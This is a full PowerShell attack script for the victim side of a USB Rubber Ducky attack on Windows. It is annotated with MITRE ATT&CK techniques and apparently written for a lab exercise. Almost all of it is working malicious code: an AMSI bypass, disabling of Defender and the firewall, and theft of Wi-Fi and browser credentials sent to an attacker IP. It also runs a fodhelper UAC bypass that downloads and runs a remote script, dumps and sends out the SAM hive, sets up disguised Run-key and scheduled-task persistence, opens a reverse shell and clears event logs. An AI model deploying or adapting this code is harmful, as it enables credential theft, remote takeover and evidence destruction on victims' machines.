# ========================================================
# USB Rubber Ducky - Attack Script (Victim-Side)
# Target: Windows 10/11 Workstation
#=========================================================


# Update these values for your environment
# The IP address of the attacker's Kali Linux machine
$AttackerIP = "192.168.18.83"

# The port where listener.py is running (HTTP server for exfiltration)
$ExfilPort = "8443"

# The port for the reverse shell listener (netcat on Kali)
$ReverseShellPort = "4444"

# Temporary file path for storing collected data before exfiltration
$LootFile = "$env:TEMP\sysinfo_$(Get-Random).txt"


# ========================================================
# STAGE 0: DEFENSE EVASION
# ========================================================
# MITRE ATT&CK: T1562.001 - Impair Defenses: Disable or Modify Tools
# MITRE ATT&CK: T1562.004 - Impair Defenses: Disable System Firewall
# MITRE ATT&CK: T1059.001 - AMSI Bypass
#
# Before executing any attack stages, we first bypass AMSI
# (Antimalware Scan Interface) and disable Windows Defender.
# This prevents the script from being detected or blocked.
#
# CIA Impact: This compromises the INTEGRITY and AVAILABILITY
# of the system's security controls. The target is left
# completely unprotected against malware and network attacks.
# ========================================================

# Check if running as admin (required for Defender changes)
$IsAdmin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole(
    [Security.Principal.WindowsBuiltinRole]::Administrator
)

if ($IsAdmin) {

    # AMSI Bypass via .NET Reflection
    # AMSI (Antimalware Scan Interface) scans all PowerShell commands
    # and can block Set-MpPreference or other flagged cmdlets.
    # We patch the amsiInitFailed field to true using reflection,
    # which tells AMSI that it failed to initialise, so it skips
    # scanning all subsequent commands.
    #
    # String concatenation ([char]65 = 'A', [char]97 = 'a') is used
    # to avoid AMSI detecting the bypass code itself, as AMSI
    # specifically flags the string "AmsiUtils".
    try {
        $a = [Ref].Assembly.GetType('System.Management.Automation.' + [char]65 + 'msiUtils')
        $f = $a.GetField([char]97 + 'msiInitFailed', 'NonPublic,Static')
        $f.SetValue($null, $true)
    }
    catch {}

    # Disable Windows Defender via Registry
    # Using registry keys instead of Set-MpPreference cmdlets
    # because reg keys bypass AMSI completely. This is a backup
    # to what the DuckyScript payload already did.
    try {
        $regPath = "HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender"
        New-Item -Path $regPath -Force -ErrorAction SilentlyContinue | Out-Null
        Set-ItemProperty -Path $regPath -Name "DisableAntiSpyware" -Value 1 -Force -ErrorAction SilentlyContinue

        $rtPath = "$regPath\Real-Time Protection"
        New-Item -Path $rtPath -Force -ErrorAction SilentlyContinue | Out-Null
        Set-ItemProperty -Path $rtPath -Name "DisableRealtimeMonitoring" -Value 1 -Force -ErrorAction SilentlyContinue
        Set-ItemProperty -Path $rtPath -Name "DisableBehaviorMonitoring" -Value 1 -Force -ErrorAction SilentlyContinue
        Set-ItemProperty -Path $rtPath -Name "DisableOnAccessProtection" -Value 1 -Force -ErrorAction SilentlyContinue
        Set-ItemProperty -Path $rtPath -Name "DisableScanOnRealtimeEnable" -Value 1 -Force -ErrorAction SilentlyContinue
    }
    catch {}

    # Disable Defender via PowerShell cmdlets (AMSI bypassed now)
    # Now that AMSI is patched, these cmdlets will not be blocked
    try {
        Set-MpPreference -DisableRealtimeMonitoring $true -Force -ErrorAction SilentlyContinue
        Set-MpPreference -DisableIOAVProtection $true -Force -ErrorAction SilentlyContinue
        Set-MpPreference -DisableBehaviorMonitoring $true -Force -ErrorAction SilentlyContinue
        Set-MpPreference -DisableScriptScanning $true -Force -ErrorAction SilentlyContinue
    }
    catch {}

    # Disable Windows Firewall (T1562.004)
    # Allows reverse shell connection to pass without being blocked
    try {
        Set-NetFirewallProfile -Profile Domain, Public, Private -Enabled False -ErrorAction SilentlyContinue
    }
    catch {}
}


# ========================================================
# STAGE 1: SYSTEM RECONNAISSANCE
# ========================================================
# MITRE ATT&CK: T1082 - System Information Discovery
# MITRE ATT&CK: T1016 - System Network Configuration Discovery
# MITRE ATT&CK: T1087.001 - Account Discovery: Local Account
#
# This stage gathers detailed information about the target
# system including hostname, operating system, current user,
# network configuration, and local user accounts. This data
# helps the attacker understand the target environment and
# plan further exploitation.
#
# CIA Impact: This compromises CONFIDENTIALITY because system
# information, network topology, and user account details
# are disclosed to an unauthorised party.
# ========================================================

# Create a header for the loot file with a timestamp
$Header = @"
========================================================
  RUBBER DUCKY ATTACK - EXFILTRATED DATA
  Timestamp: $(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')
========================================================

"@
$Header | Out-File -FilePath $LootFile -Encoding UTF8

# Gather basic system information (T1082)
# hostname: Returns the computer name
# whoami: Returns the currently logged-in user (DOMAIN\username)
# Get-CimInstance: Returns detailed OS version, architecture, domain info
$SysInfo = @"

[+] === SYSTEM INFORMATION (T1082) ===
Hostname:       $(hostname)
Current User:   $(whoami)
OS Version:     $((Get-CimInstance Win32_OperatingSystem).Caption)
OS Build:       $((Get-CimInstance Win32_OperatingSystem).BuildNumber)
Architecture:   $((Get-CimInstance Win32_OperatingSystem).OSArchitecture)
Domain:         $((Get-CimInstance Win32_ComputerSystem).Domain)
Last Boot:      $((Get-CimInstance Win32_OperatingSystem).LastBootUpTime)

"@
$SysInfo | Out-File -FilePath $LootFile -Append -Encoding UTF8

# Gather network configuration (T1016)
# Get-NetIPAddress retrieves all IP addresses assigned to network adapters
# This helps identify the target's network position and potential pivot points
$NetInfo = @"

[+] === NETWORK CONFIGURATION (T1016) ===

"@
$NetInfo | Out-File -FilePath $LootFile -Append -Encoding UTF8

# Retrieve IP addresses for all active network adapters
Get-NetIPAddress -AddressFamily IPv4 |
Where-Object { $_.IPAddress -ne "127.0.0.1" } |
Select-Object InterfaceAlias, IPAddress, PrefixLength |
Format-Table -AutoSize |
Out-File -FilePath $LootFile -Append -Encoding UTF8

# Retrieve the default gateway to understand network routing
Get-NetRoute -DestinationPrefix "0.0.0.0/0" |
Select-Object NextHop, InterfaceAlias |
Format-Table -AutoSize |
Out-File -FilePath $LootFile -Append -Encoding UTF8

# List all local user accounts to identify potential targets
# MITRE ATT&CK: T1087.001 - Account Discovery: Local Account
"[+] === LOCAL USER ACCOUNTS (T1087.001) ===" | Out-File -FilePath $LootFile -Append -Encoding UTF8
Get-LocalUser |
Select-Object Name, Enabled, LastLogon, PasswordLastSet |
Format-Table -AutoSize |
Out-File -FilePath $LootFile -Append -Encoding UTF8


# ========================================================
# STAGE 2: CREDENTIAL HARVESTING
# ========================================================
# MITRE ATT&CK: T1555 - Credentials from Password Stores
# MITRE ATT&CK: T1555.003 - Credentials from Web Browsers
#
# This stage extracts saved credentials from the target
# system including Wi-Fi passwords and browser-stored data.
# Wi-Fi passwords are stored in Windows network profiles
# and can be retrieved using the netsh command.
#
# CIA Impact: This compromises CONFIDENTIALITY because
# sensitive credentials (Wi-Fi passwords, browser logins)
# are exposed to the attacker without authorisation.
# ========================================================

"`n[+] === WI-FI CREDENTIAL HARVESTING (T1555) ===" | Out-File -FilePath $LootFile -Append -Encoding UTF8

# Extract all saved Wi-Fi profiles and their plaintext passwords
# netsh wlan show profiles: Lists all saved Wi-Fi network names
# netsh wlan show profile name=X key=clear: Shows the password in plaintext
# The passwords are stored under "Key Content" in the profile details

try {
    # Get all saved Wi-Fi profile names
    $WifiProfiles = (netsh wlan show profiles) |
    Select-String "\:(.+)$" |
    ForEach-Object { $_.Matches.Groups[1].Value.Trim() }

    foreach ($Profile in $WifiProfiles) {
        # For each profile, retrieve the password (key content)
        $ProfileDetails = netsh wlan show profile name="$Profile" key=clear

        # Extract the password from the "Key Content" field
        $Password = ($ProfileDetails | Select-String "Key Content\s+:\s+(.+)$")

        if ($Password) {
            $Pass = $Password.Matches.Groups[1].Value.Trim()
            "  SSID: $Profile | Password: $Pass" | Out-File -FilePath $LootFile -Append -Encoding UTF8
        }
        else {
            "  SSID: $Profile | Password: (none/enterprise)" | Out-File -FilePath $LootFile -Append -Encoding UTF8
        }
    }
}
catch {
    "  [!] Error harvesting Wi-Fi credentials: $_" | Out-File -FilePath $LootFile -Append -Encoding UTF8
}

# --------------------------------------------------------
# Extract browser saved credentials (T1555.003)
# --------------------------------------------------------
# Modern browsers (Chrome, Edge) store credentials in SQLite
# databases protected by DPAPI. We extract what is accessible
# without elevated privileges - specifically the Login Data
# database which contains URLs and usernames.

"`n[+] === BROWSER CREDENTIAL DATA (T1555.003) ===" | Out-File -FilePath $LootFile -Append -Encoding UTF8

# Define paths to browser credential databases
# Chrome and Edge use the same Chromium-based storage format
$BrowserPaths = @{
    "Chrome" = "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Login Data"
    "Edge"   = "$env:LOCALAPPDATA\Microsoft\Edge\User Data\Default\Login Data"
}

foreach ($Browser in $BrowserPaths.GetEnumerator()) {
    $BrowserName = $Browser.Key
    $DBPath = $Browser.Value

    if (Test-Path $DBPath) {
        "  [*] Found $BrowserName Login Data database" | Out-File -FilePath $LootFile -Append -Encoding UTF8

        try {
            # Copy the database to a temp location to avoid lock issues
            $TempDB = "$env:TEMP\$($BrowserName)_login_$(Get-Random).db"
            Copy-Item -Path $DBPath -Destination $TempDB -Force

            # Extract URL patterns from the raw database content
            $RawContent = [System.IO.File]::ReadAllText($TempDB, [System.Text.Encoding]::Default)
            $URLs = [regex]::Matches($RawContent, 'https?://[^\x00-\x1F\x7F]+')

            if ($URLs.Count -gt 0) {
                "  [*] $BrowserName - Found $($URLs.Count) saved login URLs:" | Out-File -FilePath $LootFile -Append -Encoding UTF8
                $URLs.Value | Select-Object -Unique | ForEach-Object {
                    "    - $_" | Out-File -FilePath $LootFile -Append -Encoding UTF8
                }
            }
            else {
                "  [*] $BrowserName - No saved login URLs found" | Out-File -FilePath $LootFile -Append -Encoding UTF8
            }

            # Clean up the temporary database copy
            Remove-Item -Path $TempDB -Force -ErrorAction SilentlyContinue
        }
        catch {
            "  [!] Error reading ${BrowserName}: $_" | Out-File -FilePath $LootFile -Append -Encoding UTF8
        }
    }
    else {
        "  [-] $BrowserName Login Data not found at: $DBPath" | Out-File -FilePath $LootFile -Append -Encoding UTF8
    }
}


# ========================================================
# STAGE 3: DATA EXFILTRATION
# ========================================================
# MITRE ATT&CK: T1041 - Exfiltration Over C2 Channel
#
# This stage sends all collected data to the attacker's
# HTTP server. The data is sent as a POST request with the
# loot file contents in the request body.
#
# CIA Impact: This compromises CONFIDENTIALITY because all
# harvested data (system info, credentials, network config)
# is transmitted to an unauthorised attacker's server.
# ========================================================

"`n[+] === DATA EXFILTRATION (T1041) ===" | Out-File -FilePath $LootFile -Append -Encoding UTF8
"  [*] Exfiltrating data to $AttackerIP`:$ExfilPort" | Out-File -FilePath $LootFile -Append -Encoding UTF8

try {
    # Read all collected data from the loot file
    $Data = Get-Content -Path $LootFile -Raw

    # Send the data to the attacker's HTTP listener via POST request
    Invoke-WebRequest -Uri "http://$AttackerIP`:$ExfilPort/exfil" `
        -Method POST `
        -Body $Data `
        -ContentType "text/plain" `
        -UseBasicParsing `
        -ErrorAction Stop

    "  [+] Data exfiltration successful!" | Out-File -FilePath $LootFile -Append -Encoding UTF8
}
catch {
    # MITRE ATT&CK: T1048.003 - Exfiltration Over Alternative Protocol
    "  [!] HTTP exfiltration failed: $_" | Out-File -FilePath $LootFile -Append -Encoding UTF8
    "  [*] Attempting fallback: saving loot locally" | Out-File -FilePath $LootFile -Append -Encoding UTF8
}


# ========================================================
# STAGE 4: PRIVILEGE ESCALATION
# ========================================================
# MITRE ATT&CK: T1548.002  Abuse Elevation Control: Bypass UAC
# MITRE ATT&CK: T1003.002  OS Credential Dumping: SAM
#
# This stage checks for admin privileges and attempts to
# escalate if needed via UAC bypass (fodhelper.exe method).
# If admin, it dumps the SAM and SYSTEM registry hives
# which contain hashed passwords for all local accounts.
#
# CIA Impact: This compromises INTEGRITY (admin control gained)
# and CONFIDENTIALITY (password hashes extracted).
# ========================================================

"`n[+] === PRIVILEGE ESCALATION (T1548.002) ===" | Out-File -FilePath $LootFile -Append -Encoding UTF8

# Re-check admin status (may have changed since Stage 0)
$IsAdmin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole(
    [Security.Principal.WindowsBuiltinRole]::Administrator
)

if ($IsAdmin) {
    "  [+] Already running with Administrator privileges" | Out-File -FilePath $LootFile -Append -Encoding UTF8
}
else {
    "  [*] Running as standard user - attempting UAC bypass via fodhelper.exe" | Out-File -FilePath $LootFile -Append -Encoding UTF8

    try {
        # fodhelper.exe UAC bypass: Creates a registry key that fodhelper
        # reads on launch. Since fodhelper auto-elevates (trusted binary),
        # it executes our command with admin privileges silently.
        New-Item -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Force | Out-Null

        New-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" `
            -Name "DelegateExecute" -Value "" -Force | Out-Null

        Set-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" `
            -Name "(Default)" `
            -Value "powershell -NoP -NonI -W Hidden -Exec Bypass -Command `"IEX(New-Object Net.WebClient).DownloadString('http://$AttackerIP`:$ExfilPort/attack.ps1')`"" `
            -Force

        Start-Process "C:\Windows\System32\fodhelper.exe" -WindowStyle Hidden

        "  [+] UAC bypass attempted via fodhelper.exe" | Out-File -FilePath $LootFile -Append -Encoding UTF8

        # Clean up the registry key after fodhelper reads it
        Start-Sleep -Seconds 3
        Remove-Item -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Recurse -Force -ErrorAction SilentlyContinue
        Remove-Item -Path "HKCU:\Software\Classes\ms-settings" -Recurse -Force -ErrorAction SilentlyContinue

        "  [+] Registry cleanup complete" | Out-File -FilePath $LootFile -Append -Encoding UTF8
    }
    catch {
        "  [!] UAC bypass failed: $_" | Out-File -FilePath $LootFile -Append -Encoding UTF8
    }
}

# If we have admin, dump SAM registry hive for password hash extraction
# MITRE ATT&CK: T1003.002 OS Credential Dumping: Security Account Manager
if ($IsAdmin) {
    "`n[+] === SAM HASH EXTRACTION (T1003.002) ===" | Out-File -FilePath $LootFile -Append -Encoding UTF8
    "  [*] Dumping SAM and SYSTEM registry hives..." | Out-File -FilePath $LootFile -Append -Encoding UTF8

    try {
        # The SAM database contains hashed passwords for all local accounts.
        # Combined with the SYSTEM hive (boot key), they can be cracked offline.
        $SAMPath = "$env:TEMP\sam_$(Get-Random).hiv"
        $SYSPath = "$env:TEMP\sys_$(Get-Random).hiv"

        & reg save HKLM\SAM $SAMPath /y 2>$null
        & reg save HKLM\SYSTEM $SYSPath /y 2>$null

        if ((Test-Path $SAMPath) -and (Test-Path $SYSPath)) {
            "  [+] SAM hive saved to: $SAMPath" | Out-File -FilePath $LootFile -Append -Encoding UTF8
            "  [+] SYSTEM hive saved to: $SYSPath" | Out-File -FilePath $LootFile -Append -Encoding UTF8
            "  [*] Crack with: secretsdump.py -sam sam.hiv -system sys.hiv LOCAL" | Out-File -FilePath $LootFile -Append -Encoding UTF8

            # Exfiltrate the SAM hives to the attacker as base64
            $SAMb64 = [Convert]::ToBase64String([IO.File]::ReadAllBytes($SAMPath))
            $SYSb64 = [Convert]::ToBase64String([IO.File]::ReadAllBytes($SYSPath))

            try {
                Invoke-WebRequest -Uri "http://$AttackerIP`:$ExfilPort/exfil" `
                    -Method POST `
                    -Body "=== SAM HIVE (Base64) ===`n$SAMb64`n`n=== SYSTEM HIVE (Base64) ===`n$SYSb64" `
                    -ContentType "text/plain" `
                    -UseBasicParsing `
                    -ErrorAction Stop
                "  [+] SAM hives exfiltrated successfully" | Out-File -FilePath $LootFile -Append -Encoding UTF8
            }
            catch {
                "  [!] SAM exfiltration failed: $_" | Out-File -FilePath $LootFile -Append -Encoding UTF8
            }

            # Clean up the dumped hive files from target
            Remove-Item $SAMPath -Force -ErrorAction SilentlyContinue
            Remove-Item $SYSPath -Force -ErrorAction SilentlyContinue
        }
    }
    catch {
        "  [!] SAM extraction failed (may need admin): $_" | Out-File -FilePath $LootFile -Append -Encoding UTF8
    }
}


# ========================================================
# STAGE 5: PERSISTENCE MAINTAINING ACCESS
# ========================================================
# MITRE ATT&CK: T1547.001 - Boot/Logon Autostart: Registry Run Keys
# MITRE ATT&CK: T1053.005 - Scheduled Task
#
# This stage establishes persistence so the attacker can
# regain access even after a reboot. Two methods are used:
#   1. Registry Run Key - executes payload on user login
#   2. Scheduled Task - executes payload every 30 minutes
#
# Each persistence command first disables Defender, then
# downloads the attack script, ensuring it works after reboot.
#
# CIA Impact: This compromises AVAILABILITY because the attacker
# can maintain ongoing, unauthorised access and repeatedly
# interfere with the system's normal operation.
# ========================================================

"`n[+] === PERSISTENCE MECHANISMS (T1547.001, T1053.005) ===" | Out-File -FilePath $LootFile -Append -Encoding UTF8

# Method 1: Registry Run Key (T1547.001)
# Executes every time the current user logs in.
# First disables Defender via reg.exe, then downloads attack script.
try {
    # The persistence command chain:
    #   1. reg.exe disables Defender (bypasses AMSI)
    #   2. Downloads and runs attack.ps1 from attacker's server
    $PersistCmd = "cmd /c reg add `"HKLM\SOFTWARE\Policies\Microsoft\Windows Defender`" /v DisableAntiSpyware /t REG_DWORD /d 1 /f & reg add `"HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\Real-Time Protection`" /v DisableRealtimeMonitoring /t REG_DWORD /d 1 /f & powershell -NoP -W 0 -Exec Bypass -C `"iex(irm http://$AttackerIP`:$ExfilPort/attack.ps1)`""

    # Set the registry Run key with a legitimate-looking name
    Set-ItemProperty -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run" `
        -Name "WindowsSecurityUpdate" `
        -Value $PersistCmd `
        -Force

    "  [+] Registry Run key persistence installed (T1547.001)" | Out-File -FilePath $LootFile -Append -Encoding UTF8
    "  [+] Key: HKCU\...\Run\WindowsSecurityUpdate" | Out-File -FilePath $LootFile -Append -Encoding UTF8
}
catch {
    "  [!] Registry persistence failed: $_" | Out-File -FilePath $LootFile -Append -Encoding UTF8
}

# Method 2: Scheduled Task (T1053.005)
# Runs every 30 minutes. Also disables Defender first.
try {
    $TaskName = "MicrosoftEdgeUpdateCore"
    $TaskCmd = "cmd /c reg add `"HKLM\SOFTWARE\Policies\Microsoft\Windows Defender`" /v DisableAntiSpyware /t REG_DWORD /d 1 /f & reg add `"HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\Real-Time Protection`" /v DisableRealtimeMonitoring /t REG_DWORD /d 1 /f & powershell -NoP -W 0 -Exec Bypass -C `"iex(irm http://$AttackerIP`:$ExfilPort/attack.ps1)`""

    & schtasks /create /tn $TaskName /tr $TaskCmd /sc MINUTE /mo 30 /f 2>$null

    "  [+] Scheduled task persistence installed (T1053.005)" | Out-File -FilePath $LootFile -Append -Encoding UTF8
    "  [+] Task: $TaskName (runs every 30 minutes)" | Out-File -FilePath $LootFile -Append -Encoding UTF8
}
catch {
    "  [!] Scheduled task persistence failed: $_" | Out-File -FilePath $LootFile -Append -Encoding UTF8
}


# ========================================================
# STAGE 6: REVERSE SHELL - COMMAND & CONTROL
# ========================================================
# MITRE ATT&CK: T1059.001 - PowerShell
#
# This stage establishes a reverse TCP shell back to the
# attacker's Kali machine, providing interactive command-line
# access to the target system.
#
# CIA Impact: Compromises CONFIDENTIALITY (remote file access)
# and INTEGRITY (remote system modification).
#
# The attacker must have a netcat listener running:
#   nc -lvnp 4444
# ========================================================

try {
    # Create a TCP connection to the attacker's listener
    $TCPClient = New-Object System.Net.Sockets.TCPClient($AttackerIP, $ReverseShellPort)
    $Stream = $TCPClient.GetStream()
    $Writer = New-Object System.IO.StreamWriter($Stream)
    $Writer.AutoFlush = $true
    $Buffer = New-Object System.Byte[] 1024

    # Send connection banner
    $Writer.WriteLine("========================================")
    $Writer.WriteLine("  Rubber Ducky Reverse Shell Active")
    $Writer.WriteLine("  Host: $(hostname) | User: $(whoami)")
    $Writer.WriteLine("  Time: $(Get-Date)")
    $Writer.WriteLine("========================================")
    $Writer.WriteLine("")
    $Writer.Write("PS $(Get-Location)> ")

    # Main command loop - read and execute attacker's commands
    while (($BytesRead = $Stream.Read($Buffer, 0, $Buffer.Length)) -ne 0) {
        $Command = ([Text.Encoding]::ASCII).GetString($Buffer, 0, $BytesRead).Trim()

        if ($Command -eq "exit") {
            $Writer.WriteLine("[*] Closing reverse shell connection...")
            break
        }

        try {
            $Output = (Invoke-Expression -Command $Command 2>&1) | Out-String
            $Writer.WriteLine($Output)
        }
        catch {
            $Writer.WriteLine("[!] Error executing command: $_")
        }

        $Writer.Write("PS $(Get-Location)> ")
    }

    $Writer.Close()
    $Stream.Close()
    $TCPClient.Close()
}
catch {
    # Reverse shell connection failed - continue with cleanup
}


# ========================================================
# STAGE 7: ANTI-FORENSICS - COVERING TRACKS
# ========================================================
# MITRE ATT&CK: T1070.001 - Clear Windows Event Logs
# MITRE ATT&CK: T1070.003 - Clear Command History
# MITRE ATT&CK: T1070.004 - File Deletion
#
# The final stage removes evidence of the attack from the
# target system: temporary files, command history, Run dialog
# history, and Windows Event Logs.
#
# CIA Impact: This compromises the INTEGRITY of the system's
# audit trail, making incident response and forensic analysis
# significantly more difficult.
# ========================================================

# Delete the loot file (T1070.004)
if (Test-Path $LootFile) {
    Remove-Item -Path $LootFile -Force -ErrorAction SilentlyContinue
}

# Clear PowerShell command history (T1070.003)
$HistoryPath = (Get-PSReadLineOption).HistorySavePath
if ($HistoryPath -and (Test-Path $HistoryPath)) {
    Remove-Item -Path $HistoryPath -Force -ErrorAction SilentlyContinue
}

# Clear Windows Run dialog history (T1070.003)
try {
    Remove-ItemProperty -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU" `
        -Name "*" -Force -ErrorAction SilentlyContinue
}
catch {}

# Clear recent files list
try {
    Remove-Item -Path "$env:APPDATA\Microsoft\Windows\Recent\*" -Force -Recurse -ErrorAction SilentlyContinue
}
catch {}

# Clear Windows Event Logs (T1070.001) - requires admin
$LogsToClear = @("Security", "System", "Windows PowerShell", "Microsoft-Windows-PowerShell/Operational")
foreach ($LogName in $LogsToClear) {
    try {
        & wevtutil cl $LogName 2>$null
    }
    catch {}
}

# Delete temporary browser database copies
Get-ChildItem -Path $env:TEMP -Filter "*_login_*" -ErrorAction SilentlyContinue |
Remove-Item -Force -ErrorAction SilentlyContinue

# NOTE: Persistence mechanisms are intentionally NOT cleaned up.
# They remain active so the attacker maintains access.
# To remove them manually:
#   Remove-ItemProperty -Path "HKCU:\...\Run" -Name "WindowsSecurityUpdate"
#   schtasks /delete /tn "MicrosoftEdgeUpdateCore" /f

# ========================================================
# ATTACK COMPLETE
# ========================================================
# Full attack chain executed:
#   0. Defense evasion: AMSI bypass + Defender disabled (T1562)
#   1. System reconnaissance gathered (T1082, T1016, T1087)
#   2. Wi-Fi + browser credentials harvested (T1555)
#   3. All data exfiltrated to attacker's server (T1041)
#   4. Privilege escalation via UAC bypass + SAM dump (T1548, T1003)
#   5. Persistence: registry Run key + scheduled task (T1547, T1053)
#   6. Reverse shell for interactive access (T1059.001)
#   7. Anti-forensic cleanup of evidence (T1070)
#
# CIA Impact Summary:
#   CONFIDENTIALITY: Violated credentials stolen, data exfiltrated
#   INTEGRITY: Violated system modified, defenses disabled
#   AVAILABILITY: Violated persistent backdoor, ongoing access